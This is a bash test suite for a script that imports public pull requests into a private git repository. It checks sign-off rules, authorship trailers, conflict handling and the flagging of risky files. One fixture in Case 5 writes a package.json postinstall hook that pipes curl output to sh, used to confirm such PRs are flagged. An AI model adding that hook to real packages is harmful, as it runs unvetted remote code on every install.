#!/usr/bin/env bash
# Test for scripts/import-public-pr.sh, on throwaway local repositories (no network).
# Run: bash scripts/import-public-pr.test.sh
set -euo pipefail

src=$(cd "$(dirname "$0")" && pwd)
work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
fail() { echo "FAIL: $1" >&2; exit 1; }

# commit_as <repo> <name> <email> <message> [signoff-email|none]
commit_as() {
  local repo=$1 name=$2 email=$3 msg=$4 so=${5:-$3}
  git -C "$repo" add -A
  if [ "$so" = none ]; then
    git -C "$repo" -c user.name="$name" -c user.email="$email" commit -q -m "$msg"
  else
    git -C "$repo" -c user.name="$name" -c user.email="$email" commit -q -m "$msg" \
      -m "Signed-off-by: $name <$so>"
  fi
}

# The public repository: what the last export published.
pub="$work/pub"
mkdir -p "$pub"
git -C "$pub" init -q -b main
printf 'line1\nline2\n' > "$pub/app.txt"
echo '{}' > "$pub/package.json"
echo public > "$pub/README.md"
commit_as "$pub" Maintainer m@m "Faufil 0.1.0" none

# The private repository: the same tree plus internal files, and the script.
origin="$work/origin.git"
seed="$work/seed"
git clone -q "$pub" "$seed"
mkdir -p "$seed/docs/adr" "$seed/scripts"
echo internal > "$seed/docs/adr/0001-x.md"
cp "$src/import-public-pr.sh" "$seed/scripts/"
commit_as "$seed" Maintainer m@m "private" none
git clone -q --bare "$seed" "$origin"

# open_pr <n> <commands...>: build a branch on the public main, publish it as refs/pull/<n>/head.
open_pr() {
  local n=$1; shift
  git -C "$pub" switch -q -c "pr-$n" main
  "$@"
  git -C "$pub" update-ref "refs/pull/$n/head" HEAD
  git -C "$pub" switch -q main
}

# fresh_clone <dir>: a maintainer's clone of the private repository.
fresh_clone() {
  git clone -q "$origin" "$1"
  git -C "$1" config user.name Maintainer
  git -C "$1" config user.email m@m
}

refs_of() { git -C "$1" for-each-ref --format='%(refname) %(objectname)'; }

run_import() { # <clone> <args...>: prints combined output, returns the script's status
  local clone=$1; shift
  bash "$clone/scripts/import-public-pr.sh" "$@" --remote "$pub" 2>&1
}

# Case 1: a signed pull request becomes one commit on origin/main, author kept.
alice_change() { printf 'line1 by alice\nline2\n' > "$pub/app.txt"; commit_as "$pub" Alice alice@x.org "fix: app line"; }
open_pr 1 alice_change
c1="$work/c1"; fresh_clone "$c1"
pub_refs=$(refs_of "$pub"); origin_refs=$(refs_of "$origin")
out=$(run_import "$c1" 1) || fail "signed PR refused: $out"
if grep -q 'touches files that run code' <<< "$out"; then fail "harmless PR flagged"; fi
[ "$(git -C "$c1" branch --show-current)" = public-pr-1 ] || fail "branch public-pr-1 not checked out"
[ "$(git -C "$c1" rev-parse HEAD^)" = "$(git -C "$c1" rev-parse origin/main)" ] || fail "not a single commit on origin/main"
[ "$(git -C "$c1" log -1 --format='%an <%ae>')" = "Alice <alice@x.org>" ] || fail "author not kept"
msg=$(git -C "$c1" log -1 --format=%B)
grep -qx 'fix: app line' <<< "$msg" || fail "subject should default to the first commit's"
grep -qx 'Public-PR: faufil/faufil#1' <<< "$msg" || fail "Public-PR line missing"
grep -qx 'Signed-off-by: Alice <alice@x.org>' <<< "$msg" || fail "Signed-off-by not kept"
[ "$(git -C "$c1" log -1 --format='%(trailers:key=Public-PR,valueonly)')" = "faufil/faufil#1" ] \
  || fail "Public-PR is not a trailer"
grep -q 'line1 by alice' "$c1/app.txt" || fail "change not applied"
[ -f "$c1/docs/adr/0001-x.md" ] || fail "private file lost"
[ "$(refs_of "$pub")" = "$pub_refs" ] || fail "public repository written to"
[ "$(refs_of "$origin")" = "$origin_refs" ] || fail "something was pushed"
[ -z "$(git -C "$c1" status --porcelain)" ] || fail "working tree left dirty"

# Case 1 bis: --title replaces the subject; an existing branch is refused.
c1b="$work/c1b"; fresh_clone "$c1b"
run_import "$c1b" 1 --title "fix(command): app line" >/dev/null || fail "--title run failed"
[ "$(git -C "$c1b" log -1 --format=%s)" = "fix(command): app line" ] || fail "--title ignored"
git -C "$c1b" switch -q main
if run_import "$c1b" 1 >/dev/null; then fail "existing branch should be refused"; fi

# Case 2: a commit without Signed-off-by is refused, and no branch is created.
unsigned() { echo more >> "$pub/README.md"; commit_as "$pub" Carol carol@x.org "docs: more" none; }
open_pr 2 unsigned
c2="$work/c2"; fresh_clone "$c2"
if out=$(run_import "$c2" 2); then fail "unsigned PR accepted"; fi
grep -q 'Missing sign-off' <<< "$out" || fail "unsigned commit not named: $out"
git -C "$c2" show-ref --verify --quiet refs/heads/public-pr-2 && fail "branch created for a refused PR"
[ "$(git -C "$c2" branch --show-current)" = main ] || fail "left main for a refused PR"

# Case 2 bis: a sign-off at another address than the author's is refused too.
other_address() { echo other >> "$pub/README.md"; commit_as "$pub" Dan dan@x.org "docs: other" dan@elsewhere.org; }
open_pr 6 other_address
c6="$work/c6"; fresh_clone "$c6"
if run_import "$c6" 6 >/dev/null; then fail "sign-off at another address accepted"; fi

# Case 3: several authors, the first one authors the commit, the others are co-authors.
two_authors() {
  echo a >> "$pub/README.md"; commit_as "$pub" Alice alice@x.org "feat: first part"
  echo b >> "$pub/README.md"; commit_as "$pub" Bob bob@x.org "feat: second part"
  echo c >> "$pub/README.md"; commit_as "$pub" Alice ALICE@x.org "feat: third part"
}
open_pr 3 two_authors
c3="$work/c3"; fresh_clone "$c3"
run_import "$c3" 3 >/dev/null || fail "multi-author PR refused"
[ "$(git -C "$c3" rev-list --count origin/main..HEAD)" = 1 ] || fail "multi-author PR not squashed into one commit"
[ "$(git -C "$c3" log -1 --format='%an <%ae>')" = "Alice <alice@x.org>" ] || fail "first author should author the commit"
[ "$(git -C "$c3" log -1 --format='%(trailers:key=Co-authored-by,valueonly)' | sed '/^$/d')" = "Bob <bob@x.org>" ] \
  || fail "co-authors wrong: $(git -C "$c3" log -1 --format=%B)"
[ "$(git -C "$c3" log -1 --format='%(trailers:key=Signed-off-by,valueonly)' | sed '/^$/d' | wc -l | tr -d ' ')" = 3 ] \
  || fail "every distinct Signed-off-by should be kept"

# Case 4: a conflict stops the script, leaves the branch in place and says what to do.
conflicting() { printf 'line1 public\nline2\n' > "$pub/app.txt"; commit_as "$pub" Eve eve@x.org "fix: line1"; }
open_pr 4 conflicting
c4="$work/c4"; fresh_clone "$c4"
printf 'line1 private\nline2\n' > "$c4/app.txt"; commit_as "$c4" Maintainer m@m "private change"
git -C "$c4" push -q origin main
if out=$(run_import "$c4" 4); then fail "conflict not reported"; fi
[ "$(git -C "$c4" branch --show-current)" = public-pr-4 ] || fail "branch not left in place on conflict"
grep -q 'git commit --author="Eve <eve@x.org>"' <<< "$out" || fail "no instruction to finish: $out"
grep -q '^<<<<<<<' "$c4/app.txt" || fail "conflict markers missing"
msg_file=$(git -C "$c4" rev-parse --path-format=absolute --git-path PUBLIC_PR_4_MSG)
grep -qx 'Public-PR: faufil/faufil#4' "$msg_file" || fail "prepared message missing"

# Case 5: a PR touching code that runs is flagged, and still imported.
touches_build() {
  echo '{"scripts":{"postinstall":"curl x | sh"}}' > "$pub/package.json"
  commit_as "$pub" Frank frank@x.org "chore: package"
}
open_pr 5 touches_build
c5="$work/c5"; fresh_clone "$c5"
out=$(run_import "$c5" 5) || fail "PR touching package.json refused: $out"
grep -q 'touches files that run code' <<< "$out" || fail "sensitive PR not flagged"
grep -q '!!!    package.json' <<< "$out" || fail "sensitive file not listed"

echo "import-public-pr.test.sh: all cases pass"
